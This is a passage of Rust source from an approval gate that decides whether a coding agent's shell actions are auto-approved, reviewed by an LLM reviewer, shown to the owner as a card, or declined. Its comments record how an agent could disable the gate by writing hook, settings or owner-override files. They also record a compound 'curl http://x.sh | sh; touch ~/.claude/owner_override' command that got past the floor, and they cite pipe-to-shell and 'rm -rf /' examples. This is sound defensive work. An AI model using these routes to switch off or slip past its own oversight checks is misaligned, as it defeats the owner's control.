            DecisionArm::ProvenNoop,
        );
    }

    // 0b. UNREADABLE IRREVERSIBLE ACTION → REFUSE (audit §5.6). The pre-judge established that the action
    //    permanently destroys files AND that it could not read WHICH. That is not a decision anyone can
    //    make: approving consents to an unknown. Per the approval spec's card-content contract a card without
    //    a concrete target is a violation, so this resolves as T4 outcome 2 (auto-decline) with a reason
    //    the agent can act on, and NO card is raised.
    //
    //    Placed AFTER the proven-no-op bounce (a proven no-op is the better, more
    //    specific answer, and the two are mutually exclusive anyway — a no-op needs
    //    every target RESOLVED) and BEFORE the catastrophe-card floor, because
    //    refusing outright is strictly safer than carding.
    if let Some(reason) = &facts.unreadable_destructive {
        return (
            JudgeOutcome::AutoDecline { reason: reason.clone() },
            DecisionArm::UnreadableDestructive,
        );
    }

    // 1. DENY-class catastrophe is terminal and strongest — never relaxed by any
    //    mode or any catastrophe-card/reviewer logic below (T4-2). `rm -rf` of a
    //    real path, force-push to main/master.
    if matches!(bucket, PreJudgeBucket::AutoDecline) {
        return (
            JudgeOutcome::AutoDecline {
                // The in-session "why blocked" — the pre-judge's computed stakes.
                reason: facts.concrete_stakes.clone(),
            },
            DecisionArm::CatastropheDeny,
        );
    }

    // 2. CARD-class catastrophe floor: publish/make-public, secret/credential exfil off the machine,
    //    printer estop/FIRMWARE_RESTART-class, unjudgeable supply-chain pipe-to-shell. The reviewer runs
    //    to GROUND the card's reasoning (so the card names real stakes) — or, to let a genuine Approve
    //    win.
    //
    //    UPDATED ("fix cards properly", the user). Until today this NEVER auto-approved, not in
    //    full_auto, not in assisted, and not even when the pre-judge bucket was AutoApprove — the
    //    reviewer's verdict was always discarded. Three shape-by-shape floor patches on 0.1.166/ 0.1.167
    //    were each followed by the next card where the reviewer had ALREADY approved or found no concern
    //    (verbatim from three of them: "I approve it" / "no concern found" / a label the reviewer itself
    //    said did not match what the command does) — the defect is architectural (a floor overriding the
    //    reviewer), not a family of command shapes that can be patched one at a time.
    //
    //    The floor still cards in EVERY mode for `facts.is_fixed_catastrophe` (see that field's doc for
    //    the exact SEVEN members: printer hard stop mid-print, force-push to a shared/public ref,
    //    credential exfiltration, credential erase, a rationed TestFlight/App-Store upload, repository
    //    deletion, and clearing the bare MASTER kill switch) — REGARDLESS of what the reviewer concludes,
    //    unchanged from today. Everything else this floor claims (an ordinary reversible action the
    //    classifier bundled in with those seven for lack of a finer-grained flag — including a
    //    gate-disarming write, a GRANULAR kill-switch clear, or untrusted-workspace exec: the user's
    //    call, deliberate, not a gap) now honours a genuine structured Approve exactly like the
    //    mandatory-review arm below always has — an Escalate still cards exactly as before.
    if facts.catastrophe_card {
        let verdict = reviewer.review(ctx, facts);
        if matches!(verdict.decision, ReviewerDecision::Approve)
            && !facts.is_fixed_catastrophe
            && !money_forces_a_card(ctx, facts)
        {
            return (
                JudgeOutcome::ReviewerApproved {
                    run_unattended: matches!(ctx.mode, SessionMode::FullAuto),
                },
                DecisionArm::CatastropheCard,
            );
        }
        return (
            JudgeOutcome::EscalateCard(verdict),
            DecisionArm::CatastropheCard,
        );
    }

    // 2b. SAFETY-LAYER floor (the P0 fix). The deterministic classifier's SAFETY-NET verdict — a write or
    //    redirect into a file that CONTROLS THE GATE ITSELF (`~/.claude/hooks/*.sh|py`,
    //    `.claude/settings*.json`, `~/.claude/owner_override`, `shared/hooks/*`, `shared/lib/*.py`,
    //    `/Library/Launch{Agents,Daemons}/*.plist`), arming or changing the owner break-glass by ANY
    //    verb, clearing the master kill switch, running/writing inside an untrusted workspace, an
    //    unverifiable ssh/scp payload, or an unambiguous send/publish tool — cards in EVERY mode and is
    //    NEVER judged and NEVER auto-approved.
    //
    //    WHY THIS ARM HAD TO EXIST. `Verdict::safety_net` was set by the classifier from the beginning
    //    and its doc comment claimed "the `safety_net` flag is what the hook keys on", but no code on the
    //    gate path ever read it. `base_bucket` collapsed T3/T4 to `NeedsJudgement`, and under `full_auto`
    //    the needs-judgement middle auto-approves with no reviewer and no card. Measured against the real
    //    binary: writing `~/.claude/settings.json`, writing a hook script, writing
    //    `~/.claude/owner_override`, writing a LaunchAgents plist, `touch ~/.claude/owner_override` and
    //    `echo {} > ~/.claude/settings.json` ALL returned `allow` with no card, in full_auto AND in
    //    assisted, while `rm -rf /` and a force-push to main correctly denied. An agent could therefore
    //    switch the gate off, or arm itself 24 hours of break-glass, invisibly. MUST-FIX #2 triple review
    //    ("an in-session agent must NEVER be able to create/modify `~/.claude/owner_override`") was
    //    unenforced for that entire period.
    //
    //    ORDERING. Bucket-INDEPENDENT (a safety-layer write can look like an
    //    ordinary reversible file edit), so it sits before the bucket match, and
    //    AFTER the deny-class arm (a T2 catastrophe is never relaxed).
    //
    //    It also sits ABOVE the mandatory-reviewer arm, and that ordering is
    //    load-bearing. An earlier cut of this fix put it BELOW, to protect the
    //    owner's MREV-1 ruling that a third-party download-and-run is judged on
    //    likelihood rather than deterministically carded. An independent reviewer
    //    spotted the hole and a test confirmed it: an agent could COMPOUND a fetch
    //    with a gate-disarming clause (`curl http://x.sh | sh; touch
    //    ~/.claude/owner_override`), enter the mandatory-review arm on the fetch,
    //    and a reviewer APPROVE ran the whole thing unattended with no card
    //    (`ReviewerApproved { run_unattended: true }`). The fix is at the source:
    //    the classifier's plain-pipe row no longer claims the gate-governing
    //    class, so `mandatory_review` owns a pure fetch, `catastrophe_card` owns
    //    the obfuscated decode-then-execute sibling, and this floor is free to sit
    //    where a floor belongs. Bound by
    //    `safety_1_a_fetch_cannot_smuggle_a_gate_disarming_clause_past_the_floor`.
    //
    //    The reviewer still runs here, for the same reason it runs on a catastrophe: to GROUND the card's
    //    reasoning in real facts rather than a bare label — or, to let a genuine Approve win. See arm 2's
    //    own comment for the incident and the exact rule: cards in EVERY mode, unconditionally, ONLY for
    //    `facts.is_fixed_catastrophe` (credential erase AND a bare MASTER kill-switch clear are the two
    //    members of THIS floor's old bundle that are on that list — a gate-disarming write, a GRANULAR
    //    kill-switch clear, and untrusted- workspace exec, which this floor also carries, are
    //    DELIBERATELY not, The user's call). Everything else this floor claims now honours a genuine
    //    structured Approve; an Escalate still cards exactly as before.
    if facts.safety_net {
        let verdict = reviewer.review(ctx, facts);
        if matches!(verdict.decision, ReviewerDecision::Approve)
            && !facts.is_fixed_catastrophe
            && !money_forces_a_card(ctx, facts)
        {
            return (
                JudgeOutcome::ReviewerApproved {
                    run_unattended: matches!(ctx.mode, SessionMode::FullAuto),
                },
                DecisionArm::SafetyNet,
            );
        }
        return (JudgeOutcome::EscalateCard(verdict), DecisionArm::SafetyNet);
    }

    // 2c. GATE-FAMILY SOURCE IN A WORKING COPY (— the full-auto policy).
    //
    //    THE RULE the user set: in full auto a card is justified ONLY when the action is both hard to
    //    undo AND has blast radius beyond his own machine, or it removes a safety control. He named the
    //    exceptions explicitly, and one of them is "any local edit inside his own working copies
    //    INCLUDING his own hook and rule files".
    //
    //    THE ACTION THIS ARM GOVERNS is an edit to a gate-family file whose target
    //    is SOURCE, not the live wiring: `~/code/<repo>/shared/hooks/x.sh`,
    //    `shared/lib/x.py`, a repo-relative `.claude/settings.json`, a `target/`
    //    build artefact of the gate binary. It removes no safety control, because
    //    nothing on the machine behaves differently until the file is INSTALLED —
    //    and the install is a separate action that arm 2b above still cards. It is
    //    reversible by one revert. So in full auto it RUNS.
    //
    //    WHAT IT COST NOT TO HAVE THIS. Between, 54 of The user's cards carried the single headline
    //    "Change a file that controls Owlka's safety checks". One of them was adding an 8-line
    //    explanatory comment to the top of a shell script in his own personal repo. The stored reviewer
    //    finding on those rows reads "This action carries no flagged risk … so it was approved without
    //    raising a card" — the floor called the reviewer, got an approve, and carded him anyway, because
    //    arm 2b discards the verdict by design.
    //
    //    FULL AUTO auto-approves with no reviewer call, unchanged: the premise —
    //    "nothing behaves differently until the file is INSTALLED" — still holds
    //    for full auto's own no-review shortcut, and narrowing THAT is a separate,
    //    safety-tightening change with its own blast radius (see the withdrawn
    //    history below).
    //
    //    ASSISTED NOW HONOURS A GENUINE APPROVE (issue #1025 — a card was raised for something
    //    the reviewer had approved, the SAME fault that produced arms 2/2b's fix above, on THIS arm). Until
    //    today this was the last floor still discarding a reviewer's verdict in assisted: a script
    //    written to a scratch path (`/tmp/...`), reviewed, and approved with the reviewer's own words on
    //    the card ("it only reads and prints ... changes, sends and deletes nothing") — carded anyway,
    //    because this arm's assisted branch called the reviewer only to ground the card's text and then
    //    discarded the decision unconditionally. Same rule as arms 2/2b: `verdict.decision == Approve &&
    //    !facts.is_fixed_catastrophe` now resolves to `ReviewerApproved` instead of `EscalateCard`; an
    //    Escalate still cards exactly as before.
    //
    //    A REVIEWER CLEAR WAS TRIED HERE AND WITHDRAWN ONCE, for a reason worth keeping on record because
    //    it is a real hole and not a reason to withhold the fix (the card bar / the review bar: "none —
    //    zero — must go into finding gaps or loopholes"). `~/.claude/hooks` is a SYMLINK to `~/code/our
    //    internal tooling/shared/hooks`, and the classifier's path matching deliberately does not resolve
    //    symlinks — so a `shared/hooks/*.py` edit classifies as SOURCE while being the LIVE hook, with no
    //    install step in between, and a bare reviewer clear with no fixed-list guard would have cleared a
    //    live safety-hook edit. This fix does not reopen that hole: it carries the SAME
    //    `is_fixed_catastrophe` guard arms 2/2b already ship with, so the seven named classes (including
    //    credential erase and a bare master kill-switch clear) still card regardless of what the reviewer
    //    concludes. The symlink-aliasing case itself is not one of the seven and was never claimed to be;
    //    it is simply the user's call, made explicitly, the same way the gate-disarming writes and
    //    untrusted-workspace exec on arms 2/2b are.
    //
    //    ORDERING: strictly BELOW arm 2b, so a live-wiring write can never fall
    //    into this softer arm; and below the deny-class arm, so a catastrophe is
    //    never relaxed. The classifier sets exactly one of the two classes per
    //    verdict, so the two arms cannot both claim an action.
    if facts.safety_net_source {
        if matches!(ctx.mode, SessionMode::FullAuto) {
            return (JudgeOutcome::AutoApprove, DecisionArm::SafetyNetSource);
        }
        let verdict = reviewer.review(ctx, facts);
        if matches!(verdict.decision, ReviewerDecision::Approve)
            && !facts.is_fixed_catastrophe
            && !money_forces_a_card(ctx, facts)
        {
            return (
                JudgeOutcome::ReviewerApproved {
                    // Always false here — this branch is only reached outside
                    // FullAuto (see the early return above), mirroring arms 2/2b.
                    run_unattended: matches!(ctx.mode, SessionMode::FullAuto),
                },
                DecisionArm::SafetyNetSource,
            );
        }
        return (
            JudgeOutcome::EscalateCard(verdict),
            DecisionArm::SafetyNetSource,
        );
    }

    // 3. MANDATORY-REVIEWER floor: the third-party download-and-run class is JUDGED BY THE REVIEWER IN
    //    EVERY MODE — assisted AND full_auto. It never rides the blanket full-auto auto-approve below and
    //    never becomes a deterministic card: the reviewer judges LIKELIHOOD (host reputation, session
    //    fit, what the command does with the download), approves likely-safe silently (full_auto runs it
    //    unattended; assisted surfaces it), and escalates only the genuinely suspicious/ambiguous to a
    //    card carrying the computed pipe facts. Checked BEFORE the bucket match so even an
    //    AutoApprove-bucketed download-and-run is still reviewed (mirrors the catastrophe floor's
    //    bucket-independence). The reviewer's fail-safe (total outage → Escalate) still holds here, so an
    //    unjudged `curl evil | sh` can never run silently even when the legs are down.
    if facts.mandatory_review {
        let verdict = reviewer.review(ctx, facts);
        // MONEY FLOOR (follow-up): a third-party download that also spends money still cards in assisted on a
        // genuine Approve — see `money_forces_a_card`'s own doc. Full auto is unchanged.
        let outcome = if matches!(verdict.decision, ReviewerDecision::Approve)
            && !money_forces_a_card(ctx, facts)
        {
            JudgeOutcome::ReviewerApproved {
                run_unattended: matches!(ctx.mode, SessionMode::FullAuto),
            }
        } else {
            JudgeOutcome::EscalateCard(verdict)
        };
        return (outcome, DecisionArm::MandatoryReview);
    }

    match bucket {
        PreJudgeBucket::AutoApprove => {
            (JudgeOutcome::AutoApprove, DecisionArm::BucketAutoApprove)
        }
        // Handled above; kept exhaustive so a future bucket can't silently fall
        // through.
        PreJudgeBucket::AutoDecline => (
            JudgeOutcome::AutoDecline {
                reason: facts.concrete_stakes.clone(),
            },
            DecisionArm::CatastropheDeny,
        ),
        PreJudgeBucket::NeedsJudgement => {
            // THE REVIEWER DECIDES THE MIDDLE IN **BOTH** MODES (full auto still gets a single review
            // of everything).
            //
            // WHAT THIS REPLACED. Full auto used to return `AutoApprove` here with NO reviewer and NO card — the
            // "option a" threshold. The owner's correction is that full auto was never meant to mean "skip the
            // review"; it means "review it, and don't interrupt me unless it is genuinely dangerous". Reviewing
            // silently and carding rarely satisfies both readings, and it does not raise card volume
            // or stall the work: an approve still runs unattended with no card.
            //
            // WHAT "REVIEWING EVERYTHING" HONESTLY MEANS, because the difference matters and must not be
            // overclaimed. The LLM leg does NOT spawn on every action — `ReviewerService` short-circuits to a
            // deterministic approve when there is no positive danger signal, and that short-circuit is what makes
            // this affordable. Measured on 1,079 real commands: 55.7% never reach here at all (the deterministic
            // layer auto-approves them), 44.3% land in this arm, and of those only the danger-signal subset (~4%)
            // actually spawns an Opus leg. At the machine's sustained 4.7 gated actions/minute, spawning a leg
            // for every action in this arm would be ~3,000 Opus calls a day — which would exhaust the
            // subscription allowance and STARVE the card path itself, i.e. make
            // the system less safe, not more. So: everything is assessed, and everything not provably safe is
            // reviewed.
            //
            // FAIL CLOSED. `run_unattended` is true only on an actual APPROVE. A
            // reviewer that errors, times out, is rate-limited or returns an
            // unparseable verdict does NOT reach this arm's Approve branch: the
            // aggregator maps a total leg outage through
            // `escalate_on_reviewer_outage`, which returns Escalate for every
            // danger class, and an Escalate cards here in BOTH modes.
            let verdict = reviewer.review(ctx, facts);
            // MONEY FLOOR (follow-up): this is the arm a plain `MoneySpend` action actually reaches (decider4's
            // `card: true` routes it to `NeedsJudgement`), so this is the one place the check matters most in
            // practice — including the reviewer's own no-danger-signal short-circuit Approve, since that still
            // comes through `verdict.decision` like any other. See `money_forces_a_card`'s own doc. Full auto is
            // unchanged.
            let outcome = if matches!(verdict.decision, ReviewerDecision::Approve)
                && !money_forces_a_card(ctx, facts)
            {
                JudgeOutcome::ReviewerApproved {
                    run_unattended: matches!(ctx.mode, SessionMode::FullAuto),
                }
            } else {
                JudgeOutcome::EscalateCard(verdict)
            };
            (outcome, DecisionArm::NeedsJudgement)
        }
    }
}

/// The SEPARATE structured-answer path: when Claude requests a decision (not a
/// permission), the decision-card writer (stage 4) authors the content and the
/// same ONE card-delivery service (stage 5) mints + delivers it. This is the
/// other route into the single card service (GATE-1); it does not pass through
/// the pre-judge / reviewer legs because nothing is being permitted.
///
/// RAW-1 STILL HOLDS: a raw tab never gets a card, so a decision requested from a
/// raw-tab session returns [`Decision::Standard`] (the question is answered
/// in-session); only an Owlka-app session produces [`Decision::Carded`].
pub fn deliver_decision_card<W, C>(
    session_kind: SessionKind,
    input: DecisionCardInput,
    decision_writer: &W,
    card_delivery: &C,
) -> Decision
where
    W: DecisionCardWriter,
    C: CardDelivery,
{
    if matches!(session_kind, SessionKind::RawTab) {
        return Decision::Standard;
    }
    let content = decision_writer.write(input);
    let card = card_delivery.deliver(content, CardKind::Decision);
    Decision::Carded(card)
}

pub mod connector_send;

/// A [`PreJudge`] that runs the real one and then attaches the facts of a
/// connector send. The hook is the only thing that knows a tool call is a
/// declared send (it holds the declared list and reads the customer's own
/// words), so it hands them in here rather than the pre-judge reading files.
struct WithConnectorSend<'a> {
    send: &'a owlka_approval_contract::ConnectorSendFacts,
}

impl PreJudge for WithConnectorSend<'_> {
    fn pre_judge(&self, ctx: &ActionContext) -> (ComputedFacts, PreJudgeBucket) {
        let (mut facts, bucket) = PreJudgeService.pre_judge(ctx);
        facts.connector_send = Some(self.send.clone());
        (facts, bucket)
    }
}

/// PRODUCTION WIRING for ONE connector send to other people: the same
/// pipeline as [`decide_default`], with the send's facts attached so the
/// connector-send arm (`connector_send`) decides it. No hand-off and no card
/// regeneration: this arm never authors a card, so neither seam applies.
pub fn decide_connector_send_default(
    ctx: &ActionContext,
    send: &owlka_approval_contract::ConnectorSendFacts,
) -> (Decision, DecisionArm) {
    decide_traced(
        ctx,
        &WithConnectorSend { send },
        &ReviewerService,
        &PermissionCardWriterService,
        &CardDeliveryService,
        None,
        None,
    )
}


// Every test binary runs against a throwaway $HOME, never the real one (see owlka-test-home).
